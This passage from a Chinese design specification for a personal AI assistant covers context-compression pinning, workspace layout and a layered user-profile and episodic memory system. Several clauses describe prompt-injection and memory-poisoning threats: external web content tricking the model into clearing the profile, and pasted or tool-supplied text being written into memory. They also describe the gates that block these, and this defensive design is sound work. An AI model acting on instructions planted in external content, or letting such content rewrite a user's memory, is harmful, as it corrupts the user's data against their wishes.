   - **核心状态外置（校验侧全量 + 展示侧限额，不进入摘要改写）**：代码确定性采集 `SourceIndex`（已读/改/新建文件、访问 URL、PDF 页码、M2 情景卡片、落盘 artifact 路径、失败命令与错误码；**`SourceIndex` 采集与按分支持久化维护属 1A，直接服务 `PA-CTX-05` 零 token 校验；压缩后重新挂载属 1B**）。**分离全量校验侧与摘要展示侧**：全量集合持久化于会话 JSONL 专供 `PA-CTX-05` 校验；C2 压缩挂载入摘要区块的 `SourceIndex` 视图设上限 **$\le 800\text{ Tokens}$**（优先保留已改/新建文件、本轮活跃文件、失败命令与关键 URL/PDF 页码，超限折叠早期只读条目为 `(+N 个历史只读来源，可用 search_session_history 回查)`），配合 `todo`（含验收条件）、`activeSkills[]`、硬约束与落盘工作文档（如 `plan.md`），压缩时不经 LLM 改写，统一挂载在 **C2 摘要消息的固定结构化区块内**（绝不修改静态前缀），并在区块头注明「`todo`/`activeSkills` 为压缩时刻快照，动态状态以最新 `<agent_status>` 为准」；
   - **不可压缩锚点（`/pin` 机制与容量硬帽）**：仅支持用户通过 `/pin` / `/unpin` 手动标记关键内容——支持 **`/pin <自定义硬约束文本>`** 与 **无参 `/pin` 弹出当前分支历史消息列表按 `entryId` 钉住**，经 `pi.appendEntry` **按活跃分支隔离持久化**（`/tree` 切分支时按分支重放重建；`/unpin` 仅影响下一次 C2 压缩，不改写已有摘要保缓存）；新增 `/pin` 总量硬上限控制在压缩阈值的 **20%** 以内（超限时提示先 `/unpin` 旧消息）；若会话中途调小 `maxSoftTokens` 或切换小窗口模型导致既有 `/pin` 超过新阈值 20%，**严禁静默丢弃**，改为在 TUI 预警提示 `/unpin`（仅当占新阈值 $> 50\%$ 挤占基本对话空间时暂停自动压缩并要求先 `/unpin`）；C2 压缩时所有 `pinned` 内容统一收拢进 `<pinned_requirements>` 区块并与 `SourceIndex` 合并注入摘要消息固定位置，严禁将历史 `user` 消息散落硬插破坏角色交替；
   - **结构化槽位 + 强制出处 + 失败路径**：摘要必须包含 `Goal / Constraints / Decisions / Failed Attempts / Next Steps`，并由代码强挂载精确出处索引（文件路径、PDF 页码、URL）；
   - **无损原文 + 轻量确定性回查**：原始会话 JSONL 永不物理删除；提供只读工具 `search_session_history(query, options?: { includeAllBranches?: boolean, regex?: boolean, limit?: number })` 直接对当前会话执行检索并返回命中轮次与上下文窗口（不另建会话级向量索引）——**默认复用 `ctx.sessionManager.getBranch()` 仅沿当前活跃分支检索**，隔绝 `/tree` 废弃分支；仅当显式传 `includeAllBranches: true` 时才扫描其他分支并对非活跃分支命中项强制标注 `[非当前分支]`；**默认字面量匹配且默认排除 `reasoning_content` / `thinking` 块**（显式传 `regex: true` 时校验语法、限制模式长度 $\le 200$ 字符并加防 ReDoS 超时保护）；默认按条限 Top-10 返回。

---

## 3. 用户记忆与个人知识库（第 3 章）

### 3.1 四区分离目录架构

面向 1000+ 篇 Markdown 与 PDF 个人资料，采用本地文件化四区分离设计（新增独立 `state/` 运行态目录，让 `index/` 回归 100% 纯派生；保持 `knowledge/` 单 Git 仓，暂不做外部已有笔记目录映射）：

```text
assistant-workspace/
├── assistant.config.json         # 可选工作区级配置覆写（位于 knowledge/ Git 仓库外，不纳入版本控制；全局默认与 DPAPI 凭证在 %APPDATA%\pi-assistant\）
├── evidence/                     # 1. 原始证据层（位于 Git 仓库外；只增不改，允许按策略整文件删除）
│   ├── sessions/                 #    pi 原始会话 JSONL 轨迹（所有启动目录统一重定向至此，state.sqlite 记录 project_key 归类过滤）
│   ├── raw_docs/                 #    原始资料区（只读保护，可按子目录分类存放；1A 解析 .md/.txt/纯文本 .pdf，1B 扩展 .docx/.pptx/.html/.epub/图片）
│   ├── parsed_cache/             #    1B 云端 OCR / 图片解析原始转写缓存（按 file_sha256 寻址，保障 index/ 零成本重建）
│   ├── artifacts/                #    网页快照、图片附件与大工具输出/超长粘贴落盘文件（支持留存清理）
│   ├── traces/                   #    本地 Trace 账本与按 runId/jobId 审计日志（支持留存清理）
│   └── feedback/                 #    /feedback 失败回流轨迹与归因草稿
├── knowledge/                    # 2. 知识层（唯一真相源，单一 Git 仓库管理，即 knowledge/.git；/setup 写入标准 .gitignore）
│   ├── .gitignore                #    排除 .obsidian/、.DS_Store、Thumbs.db、*.swp、~$* 等编辑器临时文件
│   ├── memory/
│   │   ├── profile/              #    M1：核心用户画像（6 个槽位文件 {slot_key}.yaml + suppressed.yaml + archive/YYYY.yaml）
│   │   └── events/               #    M2：情景记忆事件流（严格 Append-Only YYYY-MM.jsonl）
│   ├── experience/               #    程序记忆：条件行动经验与避坑指南（无论新建/修改均强制人审 Diff）
│   ├── prompts/                  #    用户自定义斜杠命令模板（如 /weekly-review）
│   ├── skills/                   #    用户自定义与 /evolve 沉淀的 Agent Skills（内置默认 Skills 随应用代码分发）
│   └── notes/                    #    个人 Markdown 笔记 + PDF 提炼笔记
│       ├── _index.md             #    标记区自动维护的目录 L0/L1 概览（不切块入库）
│       └── ...
├── state/                        # 3. 运行态持久化层（位于 Git 仓库外，不可随意删除；损坏时由 /doctor 备份重建并恢复会话登记）
│   ├── writer.lock               #    工作区单写锁（1A：记录 pid 与启动时间，未持锁实例只读记忆模式并支持被动接管）
│   ├── state.sqlite              #    SQLite（WAL + busy_timeout=5000）：profile_candidates、profile_mutations、distill_jobs、distill_watermarks（M1/M2 独立水位线与已审 entry_id）、active_sessions（跨实例活跃会话租约）、runtime_flags（如持久 /memory off 开关）、会话 project_key 与 archived_at 登记、TaskRun 检查点、幂等账本、1C hook_script_hashes（目录信任以 pi trust.json 为唯一真相源）
│   └── backups/                  #    外部受控目录写前快照（1A 落地，供 /undo-edit 使用，单文件 > 20MB 跳备份升层 3，支持留存清理）
└── index/                        # 4. 纯派生检索层（位于 Git 仓库外，可随时 rm -rf 全量重建零数据损失）
    ├── knowledge.sqlite          #    单库事务：FTS5 中文预分词 + sqlite-vec 向量 + file_manifest 增量清单 + index_meta 元信息表
    └── memory_index.sqlite       #    M2 情景记忆派生索引（物化活跃视图 + FTS5 + sqlite-vec 向量 + 抑制表向量缓存 + index_meta）
```

### 3.2 长期记忆体系（M1 核心用户画像 + M2 情景记忆 + 程序记忆归口）

1. **M1 核心用户画像（Core User Profile）子系统：`knowledge/memory/profile/`（1A）**
   - **读写分离与缓存**：采用“云端无状态异步抽取 + 候选观察池门控 + 串行有状态合并 + 进程内存缓存零延迟读取（P99 $\le 10\text{ms}$）”架构。核心画像注入预算严格控制在 **$\le 1,500\text{ Tokens}$**（复用 §2.4 中文加权 token 估算器计算，不额外引入 tokenizer 依赖）。
   - **预制槽位（6 个）**：
     | 槽位键名（`slot_key`） | 业务含义 | 生命周期类型 | 典型示例 |
     |---|---|---|---|
     | `identity_role` | 职业、专业领域、身份背景 | `permanent` | 后端开发工程师 |
     | `domain_tools` | 主力技术栈、常用软件与运行环境 | `permanent` | Java、Python、Windows |
     | `output_preference` | 回复格式、语言风格与表达习惯 | `permanent` | 回答先概括要点、提供代码示例 |
     | `hard_constraints` | 明确禁忌、底线要求与环境限制 | `permanent` | 禁止写向后兼容垫片、内网离线环境 |
     | `active_goals` | 当前阶段性目标、短期重点任务 | `temporary` | 准备后端面试 |
     | `unclassified_facts` | 未命中预制槽位的高价值补充特征 | `permanent`（兜底溢出桶，无硬 TTL，超预算按第 ③ 级 LRU 归档） | 后续用于聚类建议新槽位 |
   - **存储态与注入态分离 + 抑制表**：
     - 6 个槽位采用**每槽位 1 个 YAML 文件**（`{slot_key}.yaml`，顶层含 `schema_version`、`slot_key`、`items: [...]`），冷归档按年滚动存放于 `archive/YYYY.yaml`；单条记录含 `item_id`（ULID 格式，防多实例撞号）、`slot_key`、`content`（**$\le 80\text{ Tokens}$**，复用 §2.4 CJK 估算器兼容中英文）、`scope`（适用范围，**$\le 30\text{ Tokens}$**；上述两项对 AI 抽取严格硬限，对用户 `/memory add|edit` 或手工编辑超限仅弹轻告警不静默截断，仍受总预算 1,500 Tokens 管控）、`backstory`（形成背景）、`memory_type`（`permanent | temporary`，`unclassified_facts` 默认 `permanent`）、`inference_level`（`explicit | inferred`）、`source`（`user_manual | ai_extracted`）、`locked?: boolean`（默认 `false`，供 `/memory lock|unlock` 锁定保护）、`evidence_quotes`（来源原话 + `session_id`）、`distinct_sessions`、`first_seen_at`、`last_active_at`、`ttl_days`（`temporary` 默认 30 天）；
     - **注入态精简**：渲染 `<user_profile>` 注入 System Prompt 时**仅输出 `slot_key + content + scope`**，不注入 `backstory` 与 `evidence_quotes`；按每条约 50–60 Tokens 计，1,500 Tokens 内实际容量约 **25 条**高密度画像；
     - 独立抑制表 `suppressed.yaml`（`suppressed_items`）：纯文本记录 `{ id, slot_key, content, suppressed_at, reason }`——其中 **`id` 为 ULID 主键（如 `sup-01J...`，与 `/memory unsuppress <id>` 严格对齐）**，`reason` 取 `"user_deleted" | "user_undone" | "user_revoked"`（对应向量缓存派生存于 `index/memory_index.sqlite`），防止用户删除或撤销的条目被后台推断反复写回。**前置命中判定**：同 `slot_key` 下满足归一化文本相同，或 `bge-m3` 余弦相似度 $\ge 0.85$（可配）即视为命中；Ollama 不可用时退化为仅文本匹配，并将该 `inferred` 信号暂留候选池不直写画像。
     ```yaml
     item_id: pref-01JFQ8K2M4N6P8Q0R2S4T6V8W0
     slot_key: hard_constraints
     content: "导出供 Excel 打开的中文 CSV 默认使用 UTF-8-BOM，金额保留两位小数"
     scope: "仅限 CSV 导出，不适用于代码与 JSON"
     backstory: "处理财务报表时遇到 Excel 打开 UTF-8 CSV 中文乱码"
     memory_type: permanent
     inference_level: explicit
     source: ai_extracted
     evidence_quotes:
       - quote: "以后导出给 Excel 的中文 CSV 统一用 UTF-8-BOM，金额保留两位小数"
         session_id: "2026-11-20-csv-clean"
     distinct_sessions: 1
     first_seen_at: "2026-11-20T14:10:00+08:00"
     last_active_at: "2026-11-20T14:10:00+08:00"
     ```
   - **无状态抽取与前置过滤（Stateless Extractor，云端 DeepSeek 非思考模式）**：
     - **收口触发时机、`/fork`/`/clone` 防刷水位线与防投毒硬闸门**：砍掉空闲后台定时器，分期收敛触发——**1A**：会话切换/退出（`session_shutdown` 全部 `reason` 均入队增量，仅 `reason === "quit"` 释放显存与锁）/ `/compact` 前兜底扫描 + **启动期水位线巡检**（与 M2 共用 `distill_jobs` 队列，任务类型区分 `profile_extract` / `episode_distill`，但在 `state.sqlite` 维护独立水位线与本会话已审 `entry_id` 集合，覆盖 Windows 直接关闭终端窗口场景）+ `/memory` 显式命令 + 1A **`profile_revoke`** 对话内同步撤回工具；**`/fork` / `/clone` 继承已审水位线**：经 `/fork` 或 `/clone` 创建非空新会话时，自动将分叉点及之前全部 `entry_id` 标为新会话 M1 已审，严禁将父会话历史当成新会话复扫导致 `distinct_sessions` 被刷爆误晋升；`/tree` 切离的废弃分支中未抽轮次不扫描，切离前已落盘条目不自动回滚（用户随时可用 `/memory undo` 撤销）。1A 批量扫描时按用户轮次提取合法的 `(可选只读上一条助手消息 + 用户输入)` 对并分批送审（单批上限 $\le 6,000\text{ Tokens}$，剔除工具输出与涉外助手消息），服务端逐条在对应用户原文中做归一化原话匹配，与 1B 单轮共享同一套 Extractor 与防投毒口径；`untrustedExternalInput` 在 1A 采用确定性规则判定（超长粘贴、含外部读取/抓取结果、来自工具输出）；**1B** 接入 `intent-router` 异步信号 `intent:async:memory_write`（硬前提：`hasProfileWriteSignal === true` 且经逻辑 `OR` 合并后的 `untrustedExternalInput === false`），**1B 正常经过 `intent-router` 的轮次（无论判定 `true` 已入单轮队列或 `false` 确认无信号）均记为已审，会话结束 / `/compact` / 启动巡检的批量兜底仅补扫 `intent-router` 处于 `warming`/`degraded` 或关闭状态的轮次**，防重复抽取与回滚复活；
     - **对话内即时同步撤回（1A `profile_revoke` 只删不写工具）**：为承接“别记这个 / 把之前那条偏好删掉”等自然语言即时撤回指令，1A 向主模型暴露极简受控的 **`profile_revoke(slot_key?, keyword?, item_id?, reason)`**（**仅开放撤回/删除权限，绝不开放任何画像写/改权限**）：精准命中单条时同步删除并写入 `suppressed.yaml`（`reason: "user_revoked"`）+ 清理候选池 + 记入 `profile_mutations`；模糊命中多条时返回候选列表让用户确认，不擅自全删；未持 `writer.lock` 且主实例存活时报 `LOCK_TIMEOUT`；**防注入保护**：若当前 `TaskRun` 处于 `tainted` 或本轮 `untrustedExternalInput === true`，强制转层 3 人工确认，防外部网页诱骗模型清空用户画像；
     - **受控跨轮确认（单轮粒度 `hasExternalSource` 判定）**：Extractor 输入包含“**上一条助手消息（只读参考）+ 当前用户输入**”，当用户回应“好的，以后都这样”时允许结合上一条助手提议抽取偏好，但严禁从工具输出或外部网页正文中抽取；**按单轮助手消息粒度持久化 `hasExternalSource: boolean` 标记**（取代分支级累计 `SourceIndex`，防止第 1 轮读外部资料后整场会话跨轮确认全瘫痪）：1A 覆盖该轮读过 `evidence/raw_docs/`、`evidence/artifacts/` 或 `cwd` 外部文档，1B 叠加 `fetch_url`、`web_search`、`mcp__*` 与 `analyze_visual`——若上一条助手消息 `hasExternalSource === true`，则禁止传入上一条助手消息，只能从当前用户输入本身抽取；且**凡是依赖助手提议抽出的跨轮确认偏好，一律标为 `inferred` 进候选池**，不直写核心画像；
     - **归属过滤边界**：仅放行 `user_self_fact`，丢弃 `hypothetical_or_roleplay`、`third_party_or_material` 与 `ephemeral_task`（不做强标识 PII 或文本层凭证正则扫描拦截）；
     - **证据原话归一化容错校验**：Schema 中 `evidence_quote` 必须置于结论字段之前；服务端对原话与用户输入执行统一归一化（去空白换行、统一全半角标点、转小写）后做容错子串/高重叠度匹配，避免因标点微调误杀真实偏好；
     - **显隐式三重铁律**：默认 `NOOP` 优先，输出 `NOOP / OBSERVE_FACT / CLOSURE_EVENT / REVOKE_INTENT`；同时满足句式触发词、零跳推理与范围/持久性直白表达才标为 `explicit`，否则降级为 `inferred`。
   - **候选观察池与确定性晋升（`state/state.sqlite` `profile_candidates` 表）**：
     - `inferred` 条目禁止直写核心画像，先入 `profile_candidates` 表；按同槽位筛选后，**先经文本相似度/`bge-m3` 粗筛 Top-10 候选**再送云端非思考模型语义归并同类线索（防槽位累积过多撑爆单次 LLM 归并上下文）；
     - **确定性门控晋升**：`distinct_sessions >= 3` 且首次与最近发现时间跨度 $\ge 2$ 天；未晋升自动清理期放宽至 **30 天**；命中 **`CLOSURE_EVENT`** 时同步关闭/清理候选池中的对应未晋升线索，防止已结束目标后续复燃晋升。
   - **串行有状态合并、多实例写锁、用户权威保护与 `/memory undo` 逆向恢复（Stateful Merger）**：
     - 所有 M1 Merger 落盘进入进程内单并发串行写队列（`concurrency = 1`），并受 **1A 工作区单写锁（`state/writer.lock`，记录 `pid` 与启动时间，按进程存活判过期）**保护：仅持锁实例执行合并、追加、队列消费、Git 提交与索引同步；`state/state.sqlite` 强制启用 **`WAL` 模式 + `busy_timeout = 5000`** 支持多实例并发读写；未持锁实例以**只读记忆模式**运行（可对话、可检索，异步写入任务入 `state.sqlite` 队列等待持锁实例消费），TUI 状态栏提示 `Memory: read-only (另一实例持锁)`。**1A/1B 被动锁接管与只读同步写策略**：未持锁实例在 `session_start` 或用户执行显式 `/memory` 写/删/撤销命令前，先检测 `writer.lock` 持锁 PID 是否存活——若原主进程已退出则自动接管锁转为写者；若主实例仍存活，显式同步写/删/撤销指令直接返回 `LOCK_TIMEOUT` 提示用户在主实例（PID xxx）中操作或关闭主实例后重试（绝不私自并发写盘；1C 再补后台心跳自动主从接管）；
     - 读取当前核心画像 + `suppressed.yaml` + 新增信号/晋升候选，输出增量 Patch（`ADD / UPDATE / DELETE / NOOP`），禁止全量重写；状态冲突直接覆写并将旧条目移入 `profile/archive/YYYY.yaml` 冷归档；**乐观并发防覆盖手工编辑**：Merger 落盘目标 `{slot_key}.yaml` 前复核磁盘当前 `sha256` 与读入时快照一致，若期间被用户外部编辑器修改则放弃本次写盘，重读最新文件后重试合并 1 次（仍冲突则记告警延后）；
     - **用户权威性与防复生**：`source == "user_manual"` 条目（含经 `/memory edit` 修改或 `/memory add` 新增自动提权的条目）禁止被 `inferred` 覆盖；`locked == true` 的条目禁止任何自动静默更新或 LRU/TTL 淘汰（仅允许人工 `/memory unlock` 或显式编辑删除）；命中 `suppressed_items`（文本或语义相似度）的 `inferred` 信号直接 `NOOP` 丢弃，仅在用户后续 `explicit` 声明或手动 `/memory unsuppress` 后解除抑制——**用户再次 `explicit` 声明已抑制项时，Merger 落盘的同时自动从 `suppressed.yaml` 移除对应条目并刷新 `memory_index.sqlite` 抑制向量缓存**；
     - **静默落盘轻提示与多步真逆向 `/memory undo [mutation_id]`**：`explicit` 条目核验通过后静默写盘并弹出轻量提示；`state.sqlite` `profile_mutations` 表**按单条 item 变更各生成一条独立 `mutation_id`** 的逆向快照（保留最近 20 条，单次合并多条变更可精准单条撤销），`/memory undo` 默认撤最近一条、`/memory undo <mutation_id>` 支持指定撤销；**指定历史 `mutation_id` 撤销前必须执行当前值一致性校验**（核对目标条目当前值是否仍等于该次记录的 `after` 快照，若已被后续操作修改则拒绝覆盖并提示先撤更新变更或改用 `/memory edit|delete`），并按类型区分处理抑制表、归档副本与源候选：
       - 撤销 `ADD`：删除新条目，将其写入 `suppressed.yaml`（`reason: "user_undone"`）；若该条目来自候选池晋升，同步将该源候选标为抑制防复燃；
       - 撤销 `UPDATE`：恢复旧值，将被撤掉的新值写入 `suppressed.yaml`（`reason: "user_undone"`），**同步从 `archive/YYYY.yaml` 清理该次合并移入的对应旧值重复归档副本**；若来自候选池晋升，同步抑制源候选；
       - 撤销 `DELETE`：恢复原条目，**不写抑制表**，若抑制表已有对应项则一并移除；
       - 撤销后补打 `implicitCorrection: true` 并仅对变更路径生成一条 Git commit。
   - **生命周期、四级淘汰与快照注入**：
     - `temporary` 条目默认 `TTL = 30` 天，后续印证顺延，超期移入 `archive/YYYY.yaml`；命中 `CLOSURE_EVENT` 立即清理（并同步清理 `profile_candidates` 对应未晋升线索）；
     - **超 1,500 Tokens 四级淘汰顺序**（均移入 `archive/YYYY.yaml` 不物理删除）：① 过期/临近过期的 `temporary` → ② 其余 `temporary`（按 `last_active_at` LRU） → ③ `unclassified_facts`（LRU） → ④ `permanent` 中的 `inferred` 条目（LRU）；`source == "user_manual"`、`locked == true` 与 `hard_constraints` 永不自动淘汰，若这些保护项自身超限，启动与 `/doctor` 报警由用户手动精简；
     - 新会话 `session_start` 从进程内存缓存读取前先对 `profile/*.yaml` 执行微秒级 `mtime` 快检（感知用户在外部编辑器手工修改 Git 文件并自动重载缓存），随后渲染 `<user_profile>` 注入静态前缀锁定快照（保 Prompt Cache）。**YAML 损坏安全降级**：若某个 `{slot_key}.yaml` 因手工误编导致语法或 Schema 校验失败，**不阻塞启动**，跳过该损坏槽位（进程内保留最近有效缓存，冷启动则该槽位暂空），在 TUI 与 `/doctor` 报 `CONFIG_INVALID` 标明文件与错误行，并**暂停 Merger 向该损坏槽位静默写盘**防覆盖用户半成品。

2. **M2 情景与项目记忆（`knowledge/memory/events/YYYY-MM.jsonl` + `index/memory_index.sqlite`，`PA-MEM-07`，1A）**：
   - **严格 Append-Only 事件流与确定性物化视图**：
     - `knowledge/memory/events/YYYY-MM.jsonl` 作为 Git 唯一真相源，**严格只向当前月份文件末尾追加新行，严禁原地改写历史月份文件**；
     - 每条事件包含 ULID 格式 `id`（防多实例撞号）、操作类型 `op: "ADD" | "UPDATE" | "SUPERSEDE" | "DELETE"`、`target_id`（**所有 `UPDATE`/`SUPERSEDE`/`DELETE` 的 `target_id` 一律指向目标卡片的根 ID**，即初始 `ADD` 或 `SUPERSEDE` 建卡时的 `id`，与 `Memory TOC`/`memory_search` 展示 ID 保持一致）、确定性项目键 **`project_key`**（复用 §1.3 全项目统一 Windows 路径规范化函数与 `project_key = null` 规则）与展示名 **`project_label`**（默认目录名，仅用于展示）、可选到期时间 `expires_at: string | null`（默认 `null`，仅短期临时事务由蒸馏模型按需填写，JSONL 永不物理删除）以及数组字段 **`raw_pointers: [{ session_id, start_entry_id, end_entry_id }]`**（使用 `pi` 会话树 `entry_id` 锚点取代物理行号）；
     - `index/memory_index.sqlite`（纯派生，可随时从 `events/` 全量重建）**严格按 `YYYY-MM.jsonl` 文件名升序 + 文件内物理行号升序重放**（免疫 Windows 本机时钟回拨）执行**确定性物化 Reducer**：
       - **`UPDATE`（显式清空语义）**：状态快照字段（`topic`、`summary`、`decisions`、`open_loops`、`confidence`、`expires_at`）中，**省略字段（`undefined`）保留原值，显式传入 `[]` 或 `null` 执行清空**（支持清空已完结的 `open_loops` 或撤销 `expires_at`），其余传入值覆写为最新终态；追溯字段（`entities`、`artifacts`、`raw_pointers`）采用**去重追加合并**不丢历史，`updated_at` 取最后生效事件的 `timestamp`；
       - **`SUPERSEDE`（单条原子事件）**：单条事件同时携带完整新卡片内容与指向被取代旧卡根 ID 的 `target_id`；Reducer 在同一事务内将 `target_id` 标记为 `superseded` 并以本条事件的 `id` 作为新活跃卡片根 ID 建卡；
       - **`DELETE`（最小字段墓碑）**：仅需 `{ id, op: "DELETE", target_id, timestamp, reason? }` 最小字段集，将 `target_id` 标记为 `deleted` 在活跃视图中默认屏蔽；指向已失效目标的迟到事件忽略并记告警，同时屏蔽已超过 `expires_at` 的记录。
     ```json
     {
       "id": "evt-01JFQ8M9X2A4B6C8D0E2F4G6H8",
       "op": "ADD",
       "target_id": null,
       "session_id": "2026-11-26-note-refactor",
       "timestamp": "2026-11-26T21:30:00+08:00",
       "expires_at": null,
       "topic": "个人笔记库目录重组",
       "entities": ["Markdown", "PDF归档", "四区分离"],
       "project_key": "d:/webstormprojects/pi",
       "project_label": "pi-assistant",
       "confidence": "verified",
       "context_prefix": "[2026-11-26 会话: 个人笔记库目录重组 | 实体: Markdown, PDF归档]",
       "summary": "决定原始资料放 evidence/raw_docs/ 只读保留，提炼笔记放 knowledge/notes/ 并保留页码出处。",
       "decisions": ["采用四区分离架构", "检索索引作为纯派生可重建"],
       "open_loops": ["确定 PDF 扫描件云端 OCR 成本闸门"],
       "artifacts": ["knowledge/notes/system/note-layout.md"],
       "raw_pointers": [
         {
           "session_id": "2026-11-26-note-refactor",
           "start_entry_id": "e12",
           "end_entry_id": "e29"
         }
       ]
     }
     ```
   - **常驻轻量目录（`Memory TOC`）刷新与双池配额**：
     - **刷新铁律与超限裁剪**：仅在 **`session_start`** 用一次毫秒级纯 SQL 查询生成，拼接在静态前缀 `<user_profile>` 末尾（最多 **8 席**、总计 **$\le 400\text{ Tokens}$**，单席固定紧凑格式 `[evt_id] YYYY-MM-DD 主题 | 待办: N`，主题 $\le 20$ 字，完整结论与待办按需 `memory_get` 展开）；渲染时用 §2.4 中文 token 估算器逐席累计，超过 400 Tokens 硬上限时**先裁全局近期池尾部、再裁当前项目池尾部**（保持单席完整不腰斩）。随后**整个会话期间（含 C2 压缩后）严格冻结**以保护 Prompt Cache；中途执行 `/memory forget` 或后台蒸馏落库仅更新 SQLite 索引（立即影响检索），不改写当前静态前缀，下个会话自动刷新；冷启动为空时不注入占位块；
     - **双池配额与滑出规则**：
       - **当前项目池（最多占 `5` 席）**：按 **`project_key` 精确匹配**，**不设 30 天硬门槛**，按 `updated_at DESC` 排序且含未结 `open_loops` 的卡片优先保活，确保隔月切回老项目时关键结论与待办即时浮现；仅被本项目新卡挤出或因 `SUPERSEDE`/`DELETE`/`expires_at` 退场；
       - **全局近期池（补足余席，当前项目不足 5 条或无项目归属时顺延补满至总计 8 席）**：执行 **30 天硬窗口 + 席位挤出**，且**单个外部项目最多占 2 席**，防止单一高频项目或陈年无关项目占满首页。
   - **两阶段纯按需拉取、熔断与三轨退场**：
     - **`memory_search(query, options?: { project_key?, dateFrom?, dateTo?, includeArchived?, limit? })`**：在 `memory_index.sqlite` 活跃物化视图中执行 FTS5 + `bge-m3` 检索；**熔断门槛**取消静态原始 BM25 数值底线，改为以 **`bge-m3` 余弦相似度下限**（暂定默认 `0.50` 可配，1A 上线前用 $\ge 50$ 条自建相关/不相关查询离线标定，标定脚本纳入第 7 章评估集）作为语义主底线，仅当命中确定性高区分度精确词法条件（精确命中 `entities`/`artifacts`、完整命中双引号短语，或命中含 `_`/`-`/`.`/`/` 的代码/路径标识符）时绕过语义底线，全未命中直接空返防噪音；**Ollama 不可用降级**：当 `bge-m3` 不可达或超时时自动降级为**纯 FTS5 检索**（过滤纯停用词防止泛命中，并在返回元数据注明 `degraded: "fts_only"`），不阻断问答；
     - **三轨退场与归一化排序**：① **软衰减（主力，不删数据）**：先将 `relevance_score` 统一归一化到 `[0, 1]`（云端 Rerank 归一化得分；回退 RRF 时**取消候选集 min-max 归一化**，改按理论最大 RRF 得分 $S_{\max} = \frac{1}{k + 1}$（$k = 60$）比例归一化为 `min(1.0, rrf_score / S_max)`，离线纯 FTS5 单路降级按单路理论上限归一化，保留真实梯度防低分噪音被拉满至 `1.0`），再代入融合公式 $\text{final\_score} = 0.80 \times \text{relevance\_score} + 0.20 \times \text{recency\_decay}(d)$，其中 $\text{recency\_decay}(d) = 0.5^{d / 45}$，天数 $d$ 基于物化卡片的 `updated_at` 距今天数计算（用户显式指定时间范围时关闭衰减）；② **语义失效**：`SUPERSEDE` 与 `/memory forget` 产生的 `DELETE` 墓碑在物化视图中默认屏蔽；③ **可选硬过期**：短期临时事务超过 `expires_at` 后自动隐藏（传 `includeArchived: true` 可显式追溯）；返回结果仅含 `id`、绝对日期、`project_label`、`confidence` 与一句话摘要；
     - **`memory_get(id, includeRaw?)`**：展开完整物化卡片；当 `includeRaw: true` 时，根据 `raw_pointers` 中的 `{ session_id, start_entry_id, end_entry_id }` 沿 `pi` 会话树 `parentId` 链精准抽取活跃分支原文，彻底隔绝 `/tree` 废弃分支；若原会话文件已被用户删除，平滑返回 `{ raw: null, reason: "session_deleted" }`，卡片摘要照常可用。
   - **云端边界蒸馏、分支水位线、长会话分片、跨实例活跃租约与 GPU 让路**：
     - 在 `session_before_compact`（含 1B `turn_end`/`agent_before_settle` 边界 C2 触发点）、`session_shutdown`（全部 `reason` 均入队旧会话增量）与 `/memory flush` 触发，统一调用**云端 DeepSeek 非思考模式**（去掉 `localOnly` 分流）：在 `state.sqlite` 中维护按分支记录的 `distill_watermarks` 表（用户通过 `/fork` 或 `/clone` 触发 `reason === "fork"` 创建非空新会话时，自动将分叉叶子 `leafId` 记为新会话的 M1 + M2 初始水位线，空分叉不设水位线，避免重复蒸馏继承来的历史对话）；蒸馏时从当前活跃分支叶子出发，计算与已蒸馏路径的最近公共祖先（分叉点 `e2`），直接从原始会话 JSONL 读取 `e2` 之前（或最近 N 轮，上限 $\le 2,000\text{ Tokens}$）原文作为**只读背景**，仅将 `e2` 之后的新增片段作为**待蒸馏增量**送给模型（**长会话分片**：单批默认上限 **$\le 12,000\text{ Tokens}$**，含只读背景 $\le 2,000$ + 待蒸馏增量 $\le 10,000$，超长时按完整用户轮次拆分为多条有序 `distill_jobs` 依次蒸馏推进水位线），折叠 `untrustedExternalInput` 防投毒，检索 Top-3 相似活跃卡片执行四选一（`ADD / UPDATE / SUPERSEDE / NOOP`），以 Append-Only 追加至当月 JSONL 并刷新索引；
     - **`distill_jobs` 幂等队列、429 独立退避、死信隔离与 GPU 微批让路**：落入 `state/state.sqlite`，以 `(session_id, start_entry_id, end_entry_id, job_type)` 为唯一幂等键防重复入队与重放重复，附 `status`（`pending | running | done | failed`）与 `retry_count`；`session_shutdown` 毫秒级入队不阻塞退出；由持 `writer.lock` 的实例后台 worker 以 `concurrency = 1` 串行消费，常规业务失败按指数退避最多重试 **3 次**，超限自动转 `failed` 死信并跳过继续消费后续任务（由 `/doctor` 提醒并支持 `/memory retry-failed` 手动重跑或清理）；**因前台流式让路或遇 429 限流走独立延迟退避，不消耗 `retry_count <= 3` 配额**（连续受限超过退避窗如 30 分钟时暂停并告警）；后台 `bge-m3` 向量化强制限制单次微批上限（默认可配 **`4–8` 条/批**，落地前按本机 P95 校准）以控单批 GPU 耗时，并统一接入 §1.5 公共层 `src/runtime/ollama-client.ts` 的 4 级本地 Ollama 调度器——**任意高优前台请求在途（含 `before_agent_start` 的 `intent-router` 与 `tool_call` 的 Sidecar 审查）立即暂停新发出的 `bge-m3` 微批**，防止堵死前台超时；
     - **跨实例 `active_sessions` 租约与启动期漏蒸馏兜底巡检（覆盖 M1 + M2）**：在 `state/state.sqlite` 维护轻量 `active_sessions (session_id, pid, started_at, updated_at)` 表，所有运行中实例（含只读实例）在 `session_start`/切换会话时登记、`session_shutdown` 时注销；应对 Windows 直接关闭终端窗口导致 `session_shutdown` 未触发的场景，每次启动 `pi-assistant` 时后台毫秒级对比近期会话 JSONL 末节点与 `distill_watermarks`，**复用 PID+启动时间存活检查清理崩溃残留租约并精准跳过其他存活实例正在占用的活跃会话**，对空闲超过阈值（如 30 分钟）仍未入队的历史会话自动补建 `profile_extract` 与 `episode_distill` 任务。

3. **程序记忆归口与差异化检索规范（`Skills` + `knowledge/experience/` + 确定性脚本）**：
   - **定位与更新铁律**：不新增自动写入型记忆层，明确系统程序记忆由 **`Skills`（标准 SOP）+ `knowledge/experience/*.md`（条件避坑经验）+ 确定性脚本** 三位一体构成，坚持**在线/离线分离与人工审阅 Diff 更新**（**`knowledge/experience/*.md` 无论新建还是修改一律强制人工 Diff 审批，不走新建笔记免审**；1A/1B 踩坑后经人审沉淀，1C 通过 `/evolve` 跨轨迹离线复盘），严禁在线静默自改。
   - **`knowledge/experience/*.md` 格式与检索逻辑**（严格区别于情景记忆与普通笔记）：
     - 单篇短小精悍（建议 $\le 600$ 字；超 600 字入库不截断但 `/doctor` 报体积告警），头部强制包含 YAML frontmatter：`title`、`when_to_use`（适用条件）、`symptoms`（可选，典型报错特征/关键词）、`tags`、`status: active | deprecated`；
